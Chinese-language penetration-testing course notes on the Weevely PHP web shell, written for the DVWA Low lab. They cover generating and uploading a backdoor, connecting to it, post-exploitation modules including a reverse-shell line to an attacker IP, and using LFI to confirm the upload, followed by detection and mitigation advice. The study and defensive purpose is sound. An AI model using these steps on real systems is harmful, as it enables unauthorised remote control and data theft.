---
title: Weevely 复习笔记
published: 2026-12-15
category: 渗透测试
tags:
  - 上课
---
**Weevely 复习笔记**

**一句话记忆**：Weevely 是一款**带密码认证、加密通信、30+ 后渗透模块**的 PHP Web shell 生成与管理工具。它不是“上传就能连”的一句话木马——连接时必须提供生成时设定的密码，流量经过混淆加密，且客户端可以按需动态加载 `:file_upload`、`:backdoor_reversetcp`、`:audit_phpconf` 等模块。定位是**后渗透阶段的远程控制台**，不是初始打点工具。


### 一、工具档案（考试速查）

| 项目 | 内容 |
|---|---|
| **名称** | **Weevely**（当前主版本 weevely3，“Weaponized web shell”） |
| **性质** | **后渗透 Web shell 生成 & 连接工具**，**不是** CVE，**不是**漏洞利用程序 |
| **语言** | 服务端：**PHP**；客户端：**Python**（Kali 默认集成） |
| **核心定位** | 为**后渗透**设计，连接后可动态加载 **30+ 模块**，覆盖命令执行、文件管理、SQL 操作、端口转发、反弹 shell、权限审计等 |
| **认证机制** | **密码认证**——生成时设定密码，连接时必须提供同一密码；无密码或密码错误无法执行命令 |
| **通信加密** | 密码参与密钥派生（如密码 MD5 作为 XOR key），流量经**压缩 → XOR/替换 → Base64** 等处理，隐藏在 HTTP 请求/响应中 |
| **核心命令** | `weevely generate <password> <path>`：生成后门；`weevely <URL> <password> [cmd]`：连接；`weevely session <path>`：加载会话文件 |
| **交互方式** | 进入虚拟终端后，**Tab 键查看模块**，模块以 `:` 为前缀调用（如 `:file_upload`、`:system_info`） |
| **默认端口** | 无固定“后门端口”；后门文件通过 **Web 端口（80/443）** 通信；反弹/正向 shell 端口由模块参数决定 |
| **典型投递路径** | DVWA 场景下常上传至 **`/dvwa/hackable/uploads/`**，连接 URL 形如 `http://靶机/dvwa/hackable/uploads/xxx.php` |
| **修复 / 清除** | 删除后门 PHP 文件；修补上传/文件包含漏洞；Web 目录写权限最小化；静态查杀关注“混淆 loader + 密码验证逻辑 + 动态执行”组合 |


### 二、原理：密码门 + 混淆 loader + 加密通道

Weevely 的隐蔽性不是靠“藏参数名”这种单点技巧，而是**三层叠加**。

**第一层：载荷是“混淆的 loader”，不是明文一句话**

`weevely generate` 生成的 PHP 文件**不包含 `eval($_POST['cmd'])` 这种可直接识别的明文**。它是一个**加载器（Loader）**，内部嵌入了经过混淆和加密的有效载荷，静态扫描很难直接命中敏感函数签名。这也是它常被归为“polymorphic PHP agent”的原因——每次生成的文件在形态上都有差异。

**第二层：密码是执行的前提**

连接时提供的密码不只是“登录口令”，它**参与密钥派生**。生成的 PHP 文件中硬编码了与密码相关的校验逻辑和加密密钥材料。密码不正确，即使能访问到后门 URL，也无法触发命令执行路径。这与“上传后知道 URL 就能用”的无认证后门有本质区别。

**第三层：通信经过混淆与编码**

客户端发出的命令和服务器返回的结果，在 HTTP 层经过**压缩、XOR/替换、Base64** 等处理，并可能分散在多个请求中传递，而不是明文出现在一个 POST 参数里。服务端 PHP 负责逆变换后执行，再把结果按同样方式编码回传。因此，流量侧看到的是“看似普通的 HTTP 请求/响应”，但载荷本身是编码后的二进制/文本混合体。


### 三、手动使用流程（DVWA Low / 上传场景）

**Step 1：生成后门**

```bash
weevely generate <hello> </root/hello.php>
```

`hello` 是连接密码，`/root/hello.php` 是本地生成的后门文件路径。生成的 PHP 文件是**混淆后的 loader**，不是明文一句话。

**Step 2：上传后门到目标 Web 目录**

利用前序漏洞（如 DVWA Low 的 File Upload）将 `hello.php` 上传至可访问目录。DVWA Low 的文件上传模块会把文件保存到 **`hackable/uploads/`** 目录下，因此上传后文件的 URL 为 `http://靶机/dvwa/hackable/uploads/hello.php`。

**Step 3：连接并进入虚拟终端**

```bash
weevely http://靶机IP/dvwa/hackable/uploads/hello.php <password>
```

密码 `hello` 必须与生成时一致。连接成功后进入虚拟终端；输入任意命令即可验证密码校验是否通过（密码错误时命令不会正常执行）。

**Step 4：使用模块（Tab 补全 + `:` 前缀）**

在虚拟终端中按 **Tab** 查看可用模块，模块调用格式为 `:模块名 参数`。例如：

```text
:system_info
:audit_phpconf
:file_upload /root/hello.php backdoor.php
:file_check /var/www/html/index.php
:backdoor_reversetcp 攻击机IP 4444
```


### 四、常用后渗透模块（考试高频）

Weevely 的模块数量超过 30 个，以下按用途归类，考试中常以“**某个任务该用哪个模块**”的形式出现。

**信息收集 / 审计**：`:system_info`（系统信息）、`:system_procs`（进程列表）、`:audit_phpconf`（PHP 配置审计）、`:audit_etcpasswd`（读 passwd）、`:audit_filesystem`（弱权限文件系统审计）。

**文件操作**：`:file_upload`（上传）、`:file_download`（下载）、`:file_ls`（列目录）、`:file_check`（属性/权限/MD5）、`:file_rm`（删除）、`:file_edit`（本地编辑器编辑远程文件）。

**命令执行**：`:shell_sh`（系统 shell 命令）、`:shell_php`（PHP 代码执行）、`:shell_su`（su 执行）。

**后门 / 横向**：`:backdoor_reversetcp`（反弹 TCP shell）、`:backdoor_tcp`（正向 TCP shell）、`:backdoor_meterpreter`（启动 meterpreter 会话）。

**SQL 操作**：`:sql.query`（执行 SQL）、`:sql.console`（SQL 控制台）、`:sql.dump`（库转储）、`:bruteforce_sql`（SQL 爆破）。


### 五、检测与查杀要点

**流量侧**

Weevely 的流量经过编码/混淆，**不能依赖明文命令关键词**。较可靠的线索包括：

- 请求体中出现**固定或半固定的参数名结构**（早期版本有 `weevely=` 的检测规则，新版参数形态有所变化）；
- 参数值呈现**高熵 Base64 / 编码字符串**，且解码后可能是压缩数据或 XOR 变换后的内容；
- 同一会话中**多次请求分散传递同一命令的片段**，而不是一条请求携带完整明文命令。

**静态侧（文件查杀）**

Weevely 生成的 PHP 是**混淆 loader**，直接找 `eval($_POST[...])` 会漏报。更有效的思路是关注**组合特征**：

- 文件包含**动态执行**（`eval` / `assert` / `create_function` / `preg_replace` 的 `/e` 等）与**密码校验逻辑**共存；
- 存在**编码/解码函数**（`base64_decode`、`gzuncompress`、`str_rot13` 等）与**Cookie/请求参数读取**的组合；
- 文件本身高度混淆、字符串被打散拼接，但最终仍要落到**执行入口**。

**缓解**

- 修补文件上传与文件包含漏洞，阻断后门落地；
- Web 目录**禁止执行权限**（上传目录只允许静态文件）；
- 对 Web 目录做**周期性熵值/语义扫描**，不只依赖一句话特征；
- 监控异常出站连接（反弹 shell 会暴露目标主动外连的行为）。


### 六、DVWA Low 下 Weevely 后门路径怎么找（专题）

Weevely 后门不会“自动出现在某个固定位置”，路径取决于你把它传到了哪里。在 DVWA Low 场景下，可操作的确认 / 探测思路如下。

**路径一：直接由上传点确定（最直接）**

DVWA Low 的文件上传模块把文件保存到 **`DVWA_WEB_PAGE_TO_ROOT . "hackable/uploads/"`**，即 Web 根目录下的 `hackable/uploads/` 目录。通过 File Upload 上传 `shell.php` 后，访问 URL 就是：

```text
http://<靶机IP>/dvwa/hackable/uploads/shell.php
```

在 Metasploitable 2 的 DVWA 环境中，Weevely 后门经 File Upload 上传后的典型连接 URL 正是 `http://<靶机IP>/dvwa/hackable/uploads/<文件名>`。上传成功后页面通常也会显示该文件的相对路径，可作为第一手确认依据。

**路径二：利用 DVWA Low 文件包含（LFI）验证路径是否存在**

File Inclusion 模块在 Low 级别下只有 `$file = $_GET['page'];` 后直接 `include($file);`，**无目录前缀、无扩展名追加、无过滤**，因此 `page` 参数可以接受**绝对路径**或**路径穿越**来读取服务器文件。

要验证后门是否位于 `/var/www/dvwa/hackable/uploads/shell.php`，可以请求：

```text
http://<靶机IP>/dvwa/vulnerabilities/fi/?page=/var/www/dvwa/hackable/uploads/shell.php
```

如果页面返回该文件的 **PHP 源码**（而非“文件不存在”警告），就说明路径正确、后门已落地；如果报错，则路径不对或文件未上传成功。也可以先用路径穿越确认 DVWA 的 Web 根目录位置，再拼接 `hackable/uploads/` 来定位后门。

**路径三：利用报错信息反推绝对路径（辅助手段）**

在 File Inclusion 的 `page` 参数中传入一个不存在的文件名，DVWA Low 会抛出 PHP Warning，其中包含 `include(...) failed to open stream` 以及当前 `index.php` 的**绝对路径**。从报错中可以读出 DVWA 的安装目录（如 `/var/www/dvwa/` 或 `/var/www/html/dvwa/`），再结合 `hackable/uploads/` 拼出后门的绝对路径。这一步不直接找到后门，但能确定“Web 根在哪里”这个前提。

**路径四：参考工具默认 URI / 配置（辅助起点）**

如果后门不是通过 DVWA 上传，而是由某个自动化脚本或模块投递，可以查看该工具的默认 URI / 路径配置。例如 Metasploit 的 `exploit/unix/http/webacoo` 默认 URI 为 `/index.php`，类似的投递模块也会有默认路径字段，可作为“从哪找起”的参考。DVWA 场景下最可靠的是**路径一**和**路径二**。


### 七、考前速记卡片

> **Weevely = 带密码、加密通信、30+ 模块的后渗透 PHP Web shell 工具。不是 CVE，不是一句话木马。**
>
> - 生成：`weevely generate <password> <path>`；连接：`weevely <URL> <password>`
> - **密码参与密钥派生**，密码不对无法执行；不是“上传即用”
> - 载荷是**混淆 loader**，不是明文 `eval($_POST[...])`
> - 通信：**压缩 → XOR/替换 → Base64**，参数值高熵，可分散多请求传递
> - 模块以 **`:`** 为前缀，**Tab** 查看；高频：`:system_info`、`:file_upload`、`:audit_phpconf`、`:backdoor_reversetcp`
> - DVWA Low 上传路径：**`/dvwa/hackable/uploads/<文件名>`**；LFI Low 可**绝对路径包含**，用于验证后门是否落地
> - 定位：**后渗透**，不负责初始打点；投递依赖上传/文件包含等前序漏洞
> - 检测：流量看**高熵参数 + 多请求分散**；静态看**混淆 loader + 密码校验 + 动态执行**的组合，不靠单一关键词
> - 易错：**“有密码认证”不等于安全**——密码硬编码在后门文件中，一旦文件被读取即可还原；Weevely 的隐蔽性来自**混淆与加密**，不是不可检测。